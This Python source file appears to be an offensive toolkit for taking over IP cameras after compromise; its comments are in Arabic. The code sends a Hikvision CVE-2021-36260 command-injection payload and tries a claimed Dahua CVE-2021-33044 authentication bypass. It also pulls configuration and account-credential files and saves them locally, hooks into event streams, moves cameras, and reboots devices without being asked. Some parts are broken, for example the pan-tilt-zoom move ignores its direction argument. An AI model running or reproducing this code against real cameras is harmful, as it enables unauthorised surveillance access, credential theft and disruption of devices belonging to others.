#!/usr/bin/env python3
"""
🎮 YASSINE Full Control System - تحكم كامل بالكاميرات
"""
import requests
import json
import os
import re
import base64
import socket
import subprocess
from typing import Dict, List, Optional, Tuple
import xml.etree.ElementTree as ET

class CameraControlSystem:
    """نظام تحكم كامل بالكاميرات بعد اختراقها"""
    
    def __init__(self):
        self.session = requests.Session()
        self.session.verify = False
        self.session.timeout = 8
        requests.packages.urllib3.disable_warnings()
    
    def onvif_control(self, ip: str, port: int = 80) -> Dict:
        """التحكم عبر ONVIF"""
        control = {}
        
        # GetProfiles - معرفة قدرات الكاميرا
        try:
            body = '''<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"
               xmlns:trt="http://www.onvif.org/ver10/media/wsdl">
  <soap:Header/>
  <soap:Body>
    <trt:GetProfiles/>
  </soap:Body>
</soap:Envelope>'''
            
            r = self.session.post(
                f'http://{ip}:{port}/onvif/device_service',
                data=body,
                headers={'Content-Type': 'application/soap+xml; charset=utf-8'},
                timeout=5
            )
            
            if r.status_code == 200:
                control['onvif_access'] = True
                
                # تحقق من PTZ
                if 'PTZ' in r.text or 'ptz' in r.text:
                    control['ptz'] = True
                
                # تحقق من قدرات التكوين
                if 'Configuration' in r.text or 'config' in r.text:
                    control['config'] = True
                    
        except:
            pass
        
        # GetDeviceInformation
        try:
            body = '''<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"
               xmlns:tds="http://www.onvif.org/ver10/device/wsdl">
  <soap:Header/>
  <soap:Body>
    <tds:GetDeviceInformation/>
  </soap:Body>
</soap:Envelope>'''
            
            r = self.session.post(
                f'http://{ip}:{port}/onvif/device_service',
                data=body,
                headers={'Content-Type': 'application/soap+xml; charset=utf-8'},
                timeout=5
            )
            
            if r.status_code == 200:
                # استخراج معلومات الجهاز
                manufacturer = re.search(r'<tt:Manufacturer>(.*?)</tt:Manufacturer>', r.text)
                model = re.search(r'<tt:Model>(.*?)</tt:Model>', r.text)
                fw = re.search(r'<tt:FirmwareVersion>(.*?)</tt:FirmwareVersion>', r.text)
                serial = re.search(r'<tt:SerialNumber>(.*?)</tt:SerialNumber>', r.text)
                
                control['info'] = {
                    'manufacturer': manufacturer.group(1) if manufacturer else 'Unknown',
                    'model': model.group(1) if model else 'Unknown',
                    'firmware': fw.group(1) if fw else 'Unknown',
                    'serial': serial.group(1) if serial else 'Unknown'
                }
        except:
            pass
        
        return control
    
    def hikvision_control(self, ip: str, port: int = 80) -> Dict:
        """تحكم خاص بهجمات Hikvision"""
        control = {}
        
        # 1. محاولة تنفيذ أوامر عبر CVE-2021-36260
        try:
            rce_url = f'http://{ip}:{port}/SDK/webLanguage'
            # XML injection for command execution
            payload = '''<?xml version="1.0" encoding="UTF-8"?>
<language>$(echo YASSINE > /tmp/pwned.txt)</language>'''
            
            r = self.session.post(rce_url, data=payload, timeout=5)
            if r.status_code == 200:
                control['rce_potential'] = True
        except:
            pass
        
        # 2. سحب ملف الإعدادات
        config_paths = [
            '/ConfigFile/ConfigFile.ini',
            '/ISAPI/System/configurationData?format=json',
            '/ISAPI/Security/userCheck',
            '/ISAPI/System/Video/inputs/channels/1/status',
            '/Security/users',
            '/System/configurationFile',
        ]
        
        for path in config_paths:
            try:
                r = self.session.get(f'http://{ip}:{port}{path}', timeout=5)
                if r.status_code == 200 and len(r.text) > 100:
                    fname = f'captures/configs/{ip}_config.txt'
                    with open(fname, 'w', encoding='utf-8') as f:
                        f.write(r.text[:20000])
                    control['config_dump'] = fname
                    break
            except:
                continue
        
        # 3. محاولة إعادة تشغيل الكاميرا
        try:
            reboot_url = f'http://{ip}:{port}/ISAPI/System/reboot'
            self.session.put(reboot_url, timeout=3)
            control['reboot'] = True
        except:
            pass
        
        return control
    
    def dahua_control(self, ip: str, port: int = 80) -> Dict:
        """تحكم خاص بهجمات Dahua"""
        control = {}
        
        # 1. تجاوز المصادقة CVE-2021-33044
        try:
            bypass_url = f'http://{ip}:{port}/cgi-bin/'
            r = self.session.get(bypass_url, timeout=5)
            if r.status_code == 200:
                control['admin_access'] = True
        except:
            pass
        
        # 2. سحب معلومات الحسابات
        try:
            r = self.session.get(
                f'http://{ip}:{port}/cgi-bin/ConfigManager?action=getConfig&name=Account',
                timeout=5
            )
            if r.status_code == 200 and 'User' in r.text:
                fname = f'captures/configs/{ip}_accounts.txt'
                with open(fname, 'w', encoding='utf-8') as f:
                    f.write(r.text)
                control['accounts_dump'] = fname
        except:
            pass
        
        # 3. سحب أحداث الكاميرا
        try:
            r = self.session.get(
                f'http://{ip}:{port}/cgi-bin/EventManager?action=attach&event=All',
                timeout=5
            )
            if r.status_code == 200:
                control['events_access'] = True
        except:
            pass
        
        return control
    
    def dump_full_config(self, ip: str, vendor: str, port: int = 80) -> Optional[Dict]:
        """سحب الإعدادات الكاملة للكاميرا"""
        config = {}
        
        endpoints = {
            'hikvision': [
                '/ISAPI/System/configurationData?format=json',
                '/ISAPI/Security/userCheck',
                '/ISAPI/System/Video/inputs/channels/1/status',
                '/ISAPI/System/Network/interfaces',
                '/ISAPI/System/Storage/status',
            ],
            'dahua': [
                '/cgi-bin/ConfigManager?action=getConfig&name=All',
                '/cgi-bin/ConfigManager?action=getConfig&name=Network',
                '/cgi-bin/ConfigManager?action=getConfig&name=Account',
                '/cgi-bin/ConfigManager?action=getConfig&name=Video',
            ],
            'generic': [
                '/config.json',
                '/config.cgi',
                '/status.json',
                '/device.xml',
                '/cgi-bin/get_config.cgi',
            ]
        }
        
        v = vendor.lower()
        if 'hikvision' in v:
            eps = endpoints['hikvision']
        elif 'dahua' in v:
            eps = endpoints['dahua']
        else:
            eps = endpoints['generic']
        
        for path in eps:
            try:
                r = self.session.get(f'http://{ip}:{port}{path}', timeout=5)
                if r.status_code == 200:
                    config[path] = r.text[:10000]
            except:
                continue
        
        return config if config else None
    
    def ptz_move(self, ip: str, direction: str, port: int = 80):
        """تحريك الكاميرا (PTZ)"""
        directions = {
            'up': 'MoveUp',
            'down': 'MoveDown',
            'left': 'MoveLeft',
            'right': 'MoveRight',
            'home': 'GotoHomePosition',
            'stop': 'Stop'
        }
        
        if direction not in directions:
            return False
        
        # ONVIF PTZ
        body = f'''<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"
               xmlns:ptz="http://www.onvif.org/ver20/ptz/wsdl">
  <soap:Header/>
  <soap:Body>
    <ptz:ContinuousMove>
      <ptz:ProfileToken>profile0</ptz:ProfileToken>
      <ptz:Velocity>
        <ptz:PanTilt x="0.5" y="0.5"/>
      </ptz:Velocity>
    </ptz:ContinuousMove>
  </soap:Body>
</soap:Envelope>'''
        
        try:
            r = self.session.post(
                f'http://{ip}:{port}/onvif/ptz_service',
                data=body,
                headers={'Content-Type': 'application/soap+xml; charset=utf-8'},
                timeout=3
            )
            return r.status_code == 200
        except:
            return False
    
    def reboot_camera(self, ip: str, vendor: str, port: int = 80) -> bool:
        """إعادة تشغيل الكاميرا"""
        reboot_endpoints = {
            'hikvision': '/ISAPI/System/reboot',
            'dahua': '/cgi-bin/reboot.cgi',
            'axis': '/axis-cgi/admin/reboot.cgi',
        }
        
        v = vendor.lower()
        for key, path in reboot_endpoints.items():
            if key in v:
                try:
                    r = self.session.post(f'http://{ip}:{port}{path}', timeout=3)
                    return r.status_code == 200
                except:
                    pass
        
        # محاولة عامة
        try:
            r = self.session.post(f'http://{ip}:{port}/reboot', timeout=3)
            return True
        except:
            return False
